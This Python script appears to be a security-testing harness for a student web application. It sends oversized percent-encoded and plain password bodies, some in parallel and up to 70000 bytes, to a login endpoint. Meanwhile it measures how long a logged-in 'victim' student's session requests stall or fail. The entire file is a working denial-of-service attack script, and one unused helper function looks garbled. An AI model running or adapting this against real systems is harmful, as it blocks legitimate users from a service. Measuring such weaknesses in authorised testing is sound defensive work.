# Large login bodies: measure how long other students are blocked, per body size and encoding.
import sys, json, time, threading, statistics
sys.path.insert(0, sys.argv[1]+"/t"); import gl
W=sys.argv[1]; FORM={"Content-Type":"application/x-www-form-urlencoded"}
acc=json.load(open(W+"/t/accounts.json")); v=gl.Student("s6vic1",acc["s6vic1"]); v.login()
def probe(stop, rec):
    while not stop.is_set():
        t=time.time(); st,_,_,dt=gl.req("GET","/api/session",None,v.H(),timeout=90); rec.append((t,st,dt)); time.sleep(0.2)
def run(label, body, parallel=1):
    rec=[]; stop=threading.Event(); th=threading.Thread(target=probe,args=(stop,rec)); th.start(); time.sleep(1.5)
    res=[]; t0=time.time()
    def one(): res.append(gl.req("POST","/api/login",body,FORM,timeout=120)[::3][:1]+(gl.req.__name__,))
    hs=[]
    for _ in range(parallel):
        h=threading.Thread(target=lambda: res.append(gl.req("POST","/api/login",body,FORM,timeout=120))); h.start(); hs.append(h)
    for h in hs: h.join()
    t1=time.time(); time.sleep(1.5); stop.set(); th.join()
    during=[r for r in rec if r[0]>=t0-0.3 and r[0]<=t1]
    base=[r for r in rec if r[0]<t0-0.3]
    worst=max([r[2] for r in during] or [0]); fails=sum(1 for r in during if r[1]!=200)
    out={"label":label,"bytes":len(body),"parallel":parallel,"attack_status":sorted(r[0] for r in res),"attack_secs":round(max(r[3] for r in res),2),
         "victim_worst_s":round(worst,2),"victim_fail":fails,"victim_n":len(during),"baseline_p50":round(statistics.median([r[2] for r in base] or [0]),3)}
    print(json.dumps(out),flush=True); return out
outs=[]
for n in [1000,4000,8000,16000,32000,63000]:
    k=n//3
    outs.append(run(f"pct-escapes {n}B","username=a&password="+"%41"*k))
for n in [16000,63000]:
    outs.append(run(f"plain {n}B","username=a&password="+"A"*n))
outs.append(run("pct 16000B x4 parallel","username=a&password="+"%41"*5333,4))
outs.append(run("pct 63000B x4 parallel","username=a&password="+"%41"*21000,4))
outs.append(run("over max-body 70000B","username=a&password="+"A"*70000))
json.dump(outs,open(W+"/logs/sweep.json","w"),indent=1)
